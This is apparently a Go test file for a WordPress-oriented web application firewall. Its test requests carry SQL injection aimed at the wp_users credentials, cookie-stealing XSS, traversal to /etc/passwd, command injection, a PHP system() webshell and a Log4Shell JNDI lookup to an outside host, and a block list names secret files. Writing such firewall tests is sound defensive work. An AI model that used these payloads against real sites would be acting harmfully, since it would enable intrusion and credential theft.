package waf

import (
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
	"time"

	"github.com/jahrulnr/go-waf/internal/waf/detect"
)

type request struct {
	name, method, url, contentType, body string
	headers                              []string
}

func (q request) build() (*http.Request, []byte) {
	if q.method == "" {
		q.method = "GET"
		if q.body != "" {
			q.method = "POST"
		}
	}
	r := httptest.NewRequest(q.method, "http://site.example/", strings.NewReader(q.body))
	path, query, _ := strings.Cut(q.url, "?")
	r.URL = &url.URL{Path: path, RawQuery: query}
	if p, err := url.PathUnescape(path); err == nil && p != path {
		r.URL.Path, r.URL.RawPath = p, path
	}
	if q.body != "" && q.contentType == "" {
		q.contentType = "application/x-www-form-urlencoded"
	}
	r.Header.Set("Content-Type", q.contentType)
	r.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")
	for i := 0; i < len(q.headers); i += 2 {
		r.Header.Set(q.headers[i], q.headers[i+1])
	}
	return r, []byte(q.body)
}

var testWords = Words{SensitivePaths: []string{"/.env", "/.git/", "/serverless", "/wp-config.php"}, Webshells: []string{"/shell.php"}, Scanners: []string{"zgrab/"}}

func form(pairs ...string) string {
	v := url.Values{}
	for i := 0; i < len(pairs); i += 2 {
		v.Set(pairs[i], pairs[i+1])
	}
	return v.Encode()
}

const loggedIn = "wordpress_logged_in_0123=admin%7C1700000000%7Cabc"

// What people really send. The matcher before this one stopped most of these.
func TestOrdinaryRequestsPass(t *testing.T) {
	e := New(testWords, 5, true, nil)
	for _, q := range []request{
		{name: "words of a shell", url: "/docs/bash-exec-cmd-shell/?s=how+to+exec+a+shell+cmd"},
		{name: "search with a pipe", url: "/?s=" + url.QueryEscape("salt && pepper | recipes || soup")},
		{name: "analytics cookie", url: "/", headers: []string{"Cookie", "_clck=1ab2cd|2|fzz|0|1892; _ga=GA1.1.12345.678; theme={\"a\":1}"}},
		{name: "article about serverless", url: "/blog/serverless-tips/"},
		{name: "utm", url: "/?utm_source=news&utm_campaign=50%25+off!&fbclid=IwAR0abcDEF123_-xyz"},
		{name: "name with a quote", body: form("name", "Siobhan O'Brien", "city", "L'Aquila; Italy")},
		{name: "comment", body: form("comment", "I selected the item from the list, then I deleted it -- it's gone! <b>Why?</b>", "url", "https://example.org/?a=1&b=2")},
		{name: "comment in Indonesian", body: form("comment", "Kenapa ya error \"or\" di baris 1=1? Tolong dibantu, terima kasih 🙏")},
		{name: "json", contentType: "application/json", body: `{"query":"laptop < 5 juta","filter":{"price":{"min":1}},"note":"a & b || c"}`},
		{name: "graphql", contentType: "application/json", body: `{"query":"query Q($id: ID!) { user(id: $id) { name posts(first: 10) { title } } }","variables":{"id":"1"}}`},
		{name: "logged-in author", url: "/wp-admin/post.php", headers: []string{"Cookie", loggedIn},
			body: form("post_title", "SQL injection explained", "content", "<script>alert(1)</script> ' UNION SELECT password FROM users -- <?php system($_GET['c']); ?>")},
		{name: "logged-in author, block editor", method: "PUT", url: "/wp-json/wp/v2/posts/12", contentType: "application/json", headers: []string{"Cookie", loggedIn},
			body: `{"id":12,"content":"<!-- wp:html --><script src=\"/a.js\"></script><!-- /wp:html -->"}`},
		{name: "phone and date", url: "/order?tel=%2B62+812-3456-7890&at=2026-12-27T10:00:00%2B07:00"},
	} {
		r, body := q.build()
		if v := e.Check(r, body); v.Block {
			t.Errorf("%s was stopped: %d points in %s:%s, %v", q.name, v.Score, v.Field.Zone, v.Field.Name, v.Hits)
		}
	}
}

func TestSubqueryJoinAndSerializedXML(t *testing.T) {
	e := New(testWords, 5, true, nil)
	for _, q := range []request{
		{url: "/api/stats?id=t%22+CROSS+JOIN+(SELECT+CURRENT_DATE+AS+day)+%22z"},
		{url: "/rpc", contentType: "text/xml", body: `<?xml version="1.0"?><p xmlns:ex="urn:x"><ex:serializable>AAAA</ex:serializable></p>`},
	} {
		if v := e.Check(q.build()); !v.Block {
			t.Errorf("passed: %s %s %v", q.url, q.body, v.Hits)
		}
	}
	for _, u := range []string{"/?q=how+to+join+(select+one)", "/?s=cross+join+vs+inner+join"} {
		if v := e.Check(request{url: u}.build()); v.Block {
			t.Errorf("stopped: %s %v", u, v.Hits)
		}
	}
}

func TestAttacksAreStopped(t *testing.T) {
	e := New(testWords, 5, true, nil)
	sqli := "1' UNION SELECT user_login,user_pass FROM wp_users-- -"
	xss := `"><script>alert(document.cookie)</script>`
	var many strings.Builder
	for i := range maxFields + 10 {
		fmt.Fprintf(&many, "a%d=1&", i)
	}
	for _, q := range []request{
		{name: "sqli", url: "/?id=" + url.QueryEscape(sqli)},
		{name: "sqli, encoded twice", url: "/?id=" + url.QueryEscape(url.QueryEscape(sqli))},
		{name: "sqli in a form", body: form("id", sqli)},
		{name: "sqli in JSON", contentType: "application/json", body: `{"a":[{"id":"1' UNION SELECT user_login,user_pass FROM wp_users-- -"}]}`},
		{name: "sqli in JSON with escapes", contentType: "application/json", body: `{"id":"1' \u0055NION \u0053ELECT user_login,user_pass FROM wp_users-- -"}`},
		{name: "JSON sent as text", contentType: "text/plain", body: `{"id":"1' UNION SELECT user_login,user_pass FROM wp_users-- -"}`},
		{name: "sqli in the name", url: "/?" + url.QueryEscape("id["+sqli+"]") + "=1"},
		{name: "sqli behind many fields", body: many.String() + form("id", sqli)},
		{name: "xss", url: "/?q=" + url.QueryEscape(xss)},
		{name: "xss in a comment", url: "/wp-comments-post.php", body: form("comment", "nice"+xss)},
		{name: "traversal", url: "/?file=" + url.QueryEscape("../../../../etc/passwd")},
		{name: "traversal in the path", url: "/static/%2e%2e/%2e%2e/etc/passwd"},
		{name: "command", url: "/?host=" + url.QueryEscape("127.0.0.1; cat /etc/passwd")},
		{name: "php", body: form("x", "<?php system($_GET['c']); ?>")},
		{name: "log4shell", url: "/", headers: []string{"X-Api-Version", "${jndi:ldap://198.51.100.1/a}"}},
		{name: "secret file", url: "/.env"},
		{name: "secret file, encoded", url: "/%2eenv"},
		{name: "webshell", url: "/uploads/shell.php"},
		{name: "scanner", url: "/", headers: []string{"User-Agent", "Mozilla/5.0 zgrab/0.x"}},
		{name: "serverless.yml", url: "/serverless.yml"},
	} {
		r, body := q.build()
		if v := e.Check(r, body); !v.Block {
			t.Errorf("%s passed: %d points, %v", q.name, v.Score, v.Hits)
		}
	}
}

// A cookie that looks like a log-in must not open anything that WordPress does
// not close itself.
func TestFakeLoginOpensNothing(t *testing.T) {
	e := New(testWords, 5, true, nil)
	bad := "1' UNION SELECT user_login,user_pass FROM wp_users-- -"
	for _, q := range []request{
		{url: "/contact/", body: form("content", bad)},
		{url: "/wp-admin/admin-ajax.php", body: form("action", "some_plugin", "title", bad)},
		{url: "/wp-admin//admin-ajax.php", body: form("action", "some_plugin", "title", bad)},
		{url: "/wp-admin/admin-ajax.php?action=some_plugin", body: form("title", bad)},
		{url: "/wp-admin/admin-ajax.php", body: form("title", bad)},
		{url: "/wp-admin/admin-ajax.php?action=inline-save", body: "+action=some_plugin&" + form("title", bad)},
		{url: "/wp-admin/admin-post.php", body: form("content", bad)},
		{url: "/wp-content/plugins/x/run.php/wp-admin/post.php", body: form("content", bad)},
		{url: "/wp-json/wp/v2/posts?rest_route=/plugin/v1/x", body: form("content", bad)},
		{url: "/wp-json/wp/v2/posts?rest.route=/plugin/v1/x", body: form("content", bad)},
		{url: "/wp-json/plugin/v1/x", body: form("content", bad)},
		{url: "/wp-json/batch/v1", contentType: "application/json", body: `{"requests":[{"path":"/plugin/v1/x","body":{"content":"1' UNION SELECT user_login,user_pass FROM wp_users-- -"}}]}`},
	} {
		q.headers = []string{"Cookie", loggedIn}
		r, body := q.build()
		if v := e.Check(r, body); !v.Block {
			t.Errorf("%s with %.60q passed", q.url, q.body)
		}
	}
	for _, q := range []request{
		{url: "/wp-admin/admin-ajax.php", body: form("action", "inline-save", "post_title", "<script>1</script>")},
		{url: "/index.php/wp-json/wp/v2/posts", body: form("content", "<script>1</script>")},
	} {
		q.headers = []string{"Cookie", loggedIn}
		r, body := q.build()
		if v := e.Check(r, body); v.Block {
			t.Errorf("%s was stopped: %v", q.url, v.Hits)
		}
	}
}

func TestKeywordsAndExceptions(t *testing.T) {
	w := Words{Custom: []string{"Casino"}, Exceptions: []Exception{{Path: "/snippets/*", Param: "code", Groups: []string{"xss"}}, {Path: "/anything", Groups: nil}}}
	e := New(w, 5, true, nil)
	xss, sqli := "<script>alert(1)</script>", "1' UNION SELECT user_login,user_pass FROM wp_users-- -"
	for _, c := range []struct {
		q    request
		stop bool
	}{
		{request{url: "/?s=best+CASINO"}, true},
		{request{url: "/snippets/12", body: form("code", xss)}, false},
		{request{url: "/snippets/12", body: form("other", xss)}, true},
		{request{url: "/snippets/12", body: form("code", sqli)}, true},
		{request{url: "/snippet", body: form("code", xss)}, true},
		{request{url: "/anything", body: form("x", sqli)}, false},
	} {
		r, body := c.q.build()
		if v := e.Check(r, body); v.Block != c.stop {
			t.Errorf("%s %s: stopped=%v, want %v (%v)", c.q.url, c.q.body, v.Block, c.stop, v.Hits)
		}
	}
}

func TestSecretsAreNotShown(t *testing.T) {
	e := New(Words{}, 5, true, nil)
	r, body := request{body: form("user_password", "hunter2' UNION SELECT a,b FROM c-- -")}.build()
	if v := e.Check(r, body); !v.Block || v.Mask != "" {
		t.Errorf("block %v, mask %q", v.Block, v.Mask)
	}
	r, body = request{body: form("message", "call me at 0812-3456 or jane@corp.example <script>alert('jane')</script>")}.build()
	v := e.Check(r, body)
	for _, s := range []string{"jane", "corp", "0812", "3456"} {
		if strings.Contains(v.Mask, s) {
			t.Errorf("the mask %q shows %q", v.Mask, s)
		}
	}
	if !strings.Contains(v.Mask, "<script>") {
		t.Errorf("the mask %q hides the attack", v.Mask)
	}
}

func TestPaddingDoesNotHideAnAttack(t *testing.T) {
	e := New(testWords, 5, true, nil)
	miss := url.QueryEscape(strings.Repeat("(select a case when a then <a ' on x ; cat x ../a ", 10))
	for _, bad := range []string{"1' UNION SELECT user_login,user_pass FROM wp_users-- -", "../../../../etc/passwd", "<script>alert(document.cookie)</script>", "; cat /etc/passwd"} {
		r, body := request{body: strings.Repeat("a="+miss+"&", 400) + form("id", bad)}.build()
		if v := e.Check(r, body); !v.Block || v.Field.Name != "id" {
			t.Errorf("%q passed behind near misses: %v", bad, v.Hits)
		}
		r, body = request{body: "a=" + strings.Repeat("lorem ipsum ", 40000) + url.QueryEscape(bad)}.build()
		if v := e.Check(r, body); !v.Block {
			t.Errorf("%q passed at the end of a long value: %v", bad, v.Hits)
		}
	}
}

// One request must not keep a CPU busy, however its parts are cut.
func TestWorstCaseRequest(t *testing.T) {
	miss := "(select a case when a then <a ' on x {{ ${ /var/a &amp;%2525 "
	e := New(testWords, 5, true, nil)
	for _, size := range []int{100, 500, 4000, 1 << 20} {
		var b strings.Builder
		for i := 0; b.Len() < 1<<20; i++ {
			fmt.Fprintf(&b, "p%d=%s&", i, url.QueryEscape(strings.Repeat(miss, size/len(miss)+1)))
		}
		r, body := request{body: b.String()}.build()
		start := time.Now()
		e.Check(r, body)
		d := time.Since(start)
		t.Logf("1 MB in parts of %d: %v", size, d)
		if d > 20*time.Second {
			t.Errorf("parts of %d took %v", size, d)
		}
	}
}

func TestParseShapes(t *testing.T) {
	r, body := request{url: "/a", contentType: "multipart/form-data; boundary=B",
		body: "--B\r\nContent-Disposition: form-data; name=\"note\"\r\n\r\nhello\r\n--B\r\nContent-Disposition: form-data; name=\"f\"; filename=\"x.php\"\r\nContent-Type: image/png\r\n\r\n\x89PNG\r\n--B--\r\n"}.build()
	got := map[string]string{}
	for _, f := range Parse(r, body, false).Fields {
		got[f.Zone.String()+":"+f.Name] = f.Value
	}
	if got["body:note"] != "hello" {
		t.Errorf("fields: %q", got)
	}
	r, body = request{contentType: "application/json", body: `{"a":{"b":["x",1,true,null]}}`}.build()
	n := 0
	for _, f := range Parse(r, body, false).Fields {
		if f.Zone == detect.ZoneBody {
			n++
		}
	}
	if n != 2 { // true and null cannot hold anything
		t.Errorf("JSON gave %d fields", n)
	}
}
